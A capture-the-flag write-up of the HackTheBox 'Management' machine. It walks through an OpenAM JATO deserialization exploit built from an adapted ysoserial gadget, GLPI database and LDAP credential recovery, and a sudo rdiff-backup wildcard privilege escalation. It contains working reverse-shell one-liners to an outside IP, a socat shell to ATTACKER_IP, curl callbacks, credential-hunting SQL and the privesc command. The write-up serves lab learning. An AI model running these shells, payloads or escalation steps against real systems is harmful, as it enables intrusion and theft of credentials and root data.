---
title: "Management"
tags:
  - HTB
  - Linux
  - Web
  - Easy
---

**Date:** 2026-11-11  
**Target:** HackTheBox `Management` (OpenAM 16.0.5 to GLPI to SSH pivot to rdiff-backup privesc)  
**Focus:** Technical hiccups, wrong turns, and the fixes that unblocked each stage.

---

## 1. Encrypted JS loader (the decoy)

The entry point was an HTML page with an encrypted second-stage loader:

- AES-GCM key embedded in client-side JS (`KEY`).
- `assets/app.enc` fetched, base64-decoded, first 12 bytes used as IV, remainder as ciphertext.
- Decrypted output passed to `(0,eval)(new TextDecoder().decode(buf))`.

### Hiccup: getting the plaintext without reimplementing crypto

**Fix:** DevTools breakpoint on the `eval` line, reload with cache disabled, then in the paused console:

```js
new TextDecoder().decode(buf)
```

`copy(...)` avoids console truncation. `window.__src = ...` preserves it after resuming.

### Result

The decrypted 63 KB payload was heavily obfuscated (`obfuscator.io`-style: string-array rotation, custom base64 + `decodeURIComponent`, control-flow flattening, opaque predicates, dead code). Structurally it was a **landing-page generator**:

- Builds a large DOM via `innerHTML` (nav, hero, feature cards, pricing, footer).
- Uses `IntersectionObserver` for reveal animations.
- Wires mobile-menu/tab/overlay handlers.
- No `fetch`, XHR, WebSocket, cookie, or crypto calls in the live path.

**Conclusion:** dead end / decoy. The real path was OpenAM.

---

## 2. OpenAM discovery and the wrong CVE

OpenAM 16.0.5 was identified behind the SSO portal.

### Hiccup: mixed up two unrelated OpenAM bugs

The initial PoC was for **CVE-2026-62379**:

```xml
<CustomCallback class="com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl">
  <Attribute name="_bytecodes">BASE64_ENCODED_PAYLOAD_CLASS</Attribute>
  ...
```

The described sink was:

```java
Class.forName(className).newInstance();
```

That is **arbitrary class instantiation**, not `TemplatesImpl` bytecode execution:

- `_bytecodes` is never consumed by `newInstance()`.
- `TemplatesImpl` only defines bytecode when `getOutputProperties()` / `newTransformer()` is invoked.
- The PoC was from an AI-generated article that claimed one sink while showing a payload for another.
- A `200 OpenSSO` response was just the endpoint's normal response, not proof of execution.

### Correct path

The intended path on this box was **CVE-2026-33439**, the JATO `jato.clientSession` deserialization bug:

- Endpoint: JATO password-reset / ViewBean pages that render `<jato:form>`.
- Parameter: `jato.clientSession` (base64url-encoded serialized Java object).
- Do **not** also send `jato.pageSession`; it can abort dispatch before JSP rendering.
- Gadget chain: `PriorityQueue.readObject` to `ColumnComparator.compare` to `Column.getProperty` to `PropertyUtils` to `TemplatesImpl.getOutputProperties` to translet class init.

---

## 3. Adapting ysoserial `Click1` for OpenAM

Stock `Click1` uses:

- `org.apache.click.control.Column` / `Table`
- JDK-internal `com.sun.org.apache.xalan...TemplatesImpl`

OpenAM 16.0.5 uses:

- Repackaged Click: `org.openidentityplatform.openam.click.control.*`
- External Xalan 2.7.3: `org.apache.xalan.xsltc.trax.TemplatesImpl`
- Translet superclass: `org.apache.xalan.xsltc.runtime.AbstractTranslet`

### Code changes

- Copied `Click1.java` to `OpenAM.java`.
- Changed `Column`/`Table` imports to the repackaged package.
- Changed comparator class string to:
  `org.openidentityplatform.openam.click.control.Column$ColumnComparator`
- Copied `Gadgets.java` to `GadgetsOpenAM.java`.
- Replaced JDK-internal Xalan imports with external Xalan.
- Removed `DESERIALIZE_TRANSLET` static import/block.
- Replaced `StubTransletPayload` with external-Xalan-compatible methods.

### Hiccup: `transform` signature mismatch

External `AbstractTranslet` requires:

```java
public void transform(DOM, SerializationHandler[]) throws TransletException
public void transform(DOM, DTMAxisIterator, SerializationHandler) throws TransletException
```

The two-argument `transform(DOM, SerializationHandler)` is **final** and must not be overridden. Missing the array form leaves the stub abstract; `TemplatesImpl` then fails at `newInstance()`.

### Hiccup: `IllegalAccessError` during payload generation

```
class ysoserial.payloads.util.Gadgets cannot access class
com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl
because module java.xml does not export ...
```

`--add-opens` was not enough. `--add-exports` was required:

```bash
--add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED
--add-opens  java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED
--add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED
```

The cleaner fix is to remove all `com.sun.*` Xalan references from `GadgetsOpenAM`.

### Hiccup: Java 25 rejects `-source 6`

```
error: Source option 6 is no longer supported. Use 8 or later.
```

ysoserial's `pom.xml` hardcodes `<source>1.6</source>` and `<target>1.6</target>`. Changed both to `1.8`.

Do **not** use `<release>8</release>` for the full ysoserial build: `--release` hides JDK-internal `com.sun.*` APIs that other payloads still import. Keep `-source 1.8 -target 1.8` + `-XDignore.symbol.file`.

### Hiccup: `sun.rmi.server.ActivationGroupImpl` removed

```
cannot find symbol: class ActivationGroupImpl
```

RMI Activation was removed in JDK 17. `JRMPListener` still imports the class. Options:

1. Build with JDK 11 (last LTS with RMI Activation), or
2. Exclude the dependent files from compilation:

```xml
<excludes>
  <exclude>**/payloads/JRMPListener.java</exclude>
  <exclude>**/exploit/JenkinsListener.java</exclude>
  <exclude>**/exploit/JenkinsReverse.java</exclude>
</excludes>
```

Used the exclusion route because only the OpenAM payload was needed.

### Hiccup: OpenAM Maven POM pulled an HTTP-only Oracle dependency

```
Failed to read artifact descriptor for ...jaxrpc-impl:jar:16.0.5
Blocked mirror for repositories: [oracle-repository (http://download.oracle.com/maven)]
```

Modern Maven blocks plain HTTP repositories.

**Fix:** exclude transitive dependencies of `openam-core`:

```xml
<exclusions>
  <exclusion>
    <groupId>*</groupId>
    <artifactId>*</artifactId>
  </exclusion>
</exclusions>
```

Then add only the needed jars explicitly (`xalan`, `serializer`, `click-nodeps`, `jakarta.servlet-api`). Alternatively, reinstall the local artifact with a minimal generated POM.

### Hiccup: `ClassNotFoundException: jakarta.servlet.ServletContext`

Serialization walks the `Column`/`Table` object graph and needs the servlet API classes to inspect fields.

**Fix:** add:

```xml
<dependency>
  <groupId>jakarta.servlet</groupId>
  <artifactId>jakarta.servlet-api</artifactId>
  <version>6.0.0</version>
</dependency>
```

OpenAM runs on Tomcat 10+ (Jakarta), not `javax.servlet`.

### Hiccup: jar completeness checks

Verified the fat jar contained:

- `org/openidentityplatform/openam/click/control/Column.class`
- `Column$ColumnComparator.class`
- `org/apache/xalan/xsltc/trax/TemplatesImpl.class`
- `GadgetsOpenAM$StubTransletPayload.class`
- `ysoserial/payloads/OpenAM.class`

Also had to check support classes: `Table`, `PropertyUtils`, `AbstractTranslet`, `TransformerFactoryImpl`, `SerializationHandler`, `DTMAxisIterator`.

---

## 4. Payload generation and the `${IFS}` quoting saga

### Hiccup: `%q` output looked like real backslashes

`printf '%q'` is a shell-escaped *display*, not the raw value. To inspect raw bytes:

```bash
printf '%s' "$CMD" | od -An -c
```

### Hiccup: local shell expanded `${IFS}`

Using double quotes locally caused `${IFS}` to become spaces and `>`/`&` to be interpreted. Fix: single quotes, a quoted heredoc, or a Python `subprocess` wrapper that passes an exact argv.

### Hiccup: `Runtime.exec(String)` has no shell

`Runtime.exec(String)` splits on whitespace. `bash -i >& /dev/tcp/... 0>&1` was tokenized into broken arguments. The shell never saw the redirections.

**Fix:** wrap the script in `bash -c` and keep it one token with `${IFS}`.

### Hiccup: bash not in PATH

The `curl` callback worked, but `bash -c curl${IFS}...` did not. Enumerated via `/bin/sh` + `command -v`:

```text
/bin/sh -c curl${IFS}http://IP:PORT/found-bash-$(command${IFS}-v${IFS}bash)
```

Result: bash is at `/usr/bin/bash`, not available as bare `bash` to the Java process's PATH.

### Hiccup: `${IFS}` inside the redirection target

The reverse shell:

```text
/usr/bin/bash -c /usr/bin/bash${IFS}-i${IFS}>&${IFS}/dev/tcp/IP/2002${IFS}0>&1
```

failed with:

```text
/dev/tcp/.../2002${IFS}0: ambiguous redirect
```

Bash parses redirections before expansion; the `0` joined the target word.

### Working reverse shell

```text
/usr/bin/bash -c /usr/bin/bash${IFS}-i${IFS}>&/dev/tcp/10.10.16.182/2002${IFS}<&1
```

Key changes:

- No `${IFS}` inside the redirection target: use `>&/dev/tcp/IP/PORT`.
- Replace `0>&1` with `<&1` to duplicate stdout to stdin without an ambiguous fd number.

Also ensured the listener was a raw `nc -lvnp 2002`, not the Python HTTP server; the HTTP server would accept the TCP connection and speak HTTP.

---

## 5. TTY upgrade

### Hiccup: `bash: cannot set terminal process group ... Inappropriate ioctl for device`

This is a warning, not a fatal error: `bash -i` has no controlling terminal on a socket.

Diagnosis:

```bash
tty
```

- `not a tty` to no pty.
- `/dev/pts/N` to pty is present.

### Methods

1. Python pty:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then locally:

- Ctrl+Z (suspends local `nc`)
- `stty raw -echo; fg`
- Enter twice
- `export TERM=xterm-256color`
- `stty rows R columns C`

The `stty raw -echo` must run **locally**, not on the target.

2. `script` if Python is absent:

```bash
script -q -c /bin/bash /dev/null
# or
script -qc /bin/bash /dev/null
```

3. `socat` for a clean full TTY:

Attacker:

```bash
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

Target:

```bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

### Hiccup: running `stty raw -echo` on the remote side

It changes the remote pty, not the local terminal. The Ctrl+Z/`fg` step is local job control for `nc`.

---

## 6. Privilege escalation

### Stage 1: OpenAM was a rabbit hole

OpenAM's secrets live in:

- `AMConfig.properties`
- `.storepass` / `.keypass`
- `keystore.jceks` (aliases like `configstorepwd`, `dsameuserpwd`)
- `config.xml`, `serverconfig.xml`
- Tomcat `tomcat-users.xml`, `server.xml`, `bin/setenv.sh`

The keystore values are encrypted/protected; decrypting them required OpenAM internals. This was not the intended path.

### Stage 2: GLPI config to MariaDB

Found GLPI's `config_db.php` with MariaDB credentials.

**Wrong turn:** `glpi_users` bcrypt hashes. Those are web-app users, not local OS accounts, and bcrypt cracking is slow.

**Correct direction:** service-account credentials in GLPI's LDAP configuration table (`glpi_authldaps`):

```sql
SELECT id, name, host, basedn, binddn, bindpassword FROM glpi_authldaps;
```

Also searched the schema for password-like columns:

```sql
SELECT TABLE_NAME, COLUMN_NAME
FROM information_schema.COLUMNS
WHERE TABLE_SCHEMA = 'glpidb'
  AND (COLUMN_NAME LIKE '%pass%'
    OR COLUMN_NAME LIKE '%secret%'
    OR COLUMN_NAME LIKE '%token%'
    OR COLUMN_NAME LIKE '%bind%');
```

The LDAP bind password was encrypted with GLPI's `GLPIKEY` (found next to the config; XChaCha20-Poly1305 / GLPI `Toolbox` encryption). Decrypted it and reused the credentials for SSH as `owen`.

### Stage 3: sudo rdiff-backup wildcard

Sudo rule:

```text
sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only *
```

The trailing `*` allows appending another `--restrict-path`, overriding `/opt/backup`.

**Mistake:** local command:

```bash
sudo rdiff-backup owen@TARGET:://root ./root
```

This uses the default remote schema, which runs `rdiff-backup --server` as `owen`, not root. Result: permission denied reading `/root`.

**Also contributed:** local `sudo` made the local `ssh` run as root (root often lacks owen's key/agent), and the previous run may have created `./root` owned by root.

**Working command:**

```bash
rdiff-backup -v9 --remote-schema \
  'ssh -C %s sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path /root' \
  owen@TARGET::/root /tmp/rootbk
```

Key points:

- `--remote-schema` makes the remote server run through `sudo`.
- The appended `--restrict-path /root` overrides the original restriction.
- Run the local client without `sudo`.
- Use a fresh, user-owned destination such as `/tmp/rootbk`.
- Source path `::/root` matches the server's restrict path.

The decisive fix was the **custom remote schema**, not the local directory. The local changes only removed secondary SSH-auth and root-owned-destination failure modes.

---

## 7. Lessons / recurring themes

| Theme | Lesson |
|---|---|
| Client-side crypto | A key shipped to the browser is not a secret. |
| Obfuscated JS | Heavy obfuscation can hide a decoy; check runtime behavior, not just source. |
| CVE mismatch | Verify the sink (`Class.forName().newInstance()` vs `getOutputProperties()`) before trusting a PoC. |
| HTTP 200 | Not proof of exploitation; use OOB callbacks. |
| Java modules | `--add-opens` ≠ `--add-exports`; `--release` hides internal APIs. |
| JDK drift | Removed classes (`ActivationGroupImpl`) break old tooling; build with an older JDK or exclude. |
| Maven | Transitive POMs can pull broken/HTTP-only repos; wildcard exclusions are useful for local tooling. |
| Serialization | The serializer needs all field types on the classpath, even if they never appear in the payload. |
| Shell quoting | Separate local shell, `Runtime.exec` tokenization, and target shell. Single quotes / heredoc / Python argv. |
| `Runtime.exec` | No shell. Use `bash -c`, array-form `exec`, or `${IFS}` tricks. |
| Redirection parsing | `${IFS}` in redirect targets causes ambiguous redirects; `>&/dev/tcp/...` + `<&1` avoids it. |
| TTY | `bash -i` needs a pty; local `stty raw -echo` is separate. |
| Privesc | Don't crack bcrypt web hashes; look for service-account config secrets. |
| rdiff-backup | `--remote-schema` controls the remote server's identity; sudoers applies to the server, not the local client. |

---

## 8. Final chain

1. Decrypt AES-GCM loader (DevTools) to obfuscated decoy landing page.
2. Identify OpenAM 16.0.5.
3. Use CVE-2026-33439 JATO `jato.clientSession` deserialization, not CVE-2026-62379.
4. Adapt ysoserial `Click1` to OpenAM's repackaged Click classes + external Xalan.
5. Generate and send a `TemplatesImpl` translet payload to reverse shell as `openam`.
6. Find GLPI DB credentials to MariaDB to LDAP bind secret to decrypt with GLPI key to SSH as `owen`.
7. Abuse `sudo rdiff-backup` wildcard with a custom `--remote-schema` to back up `/root` to root.
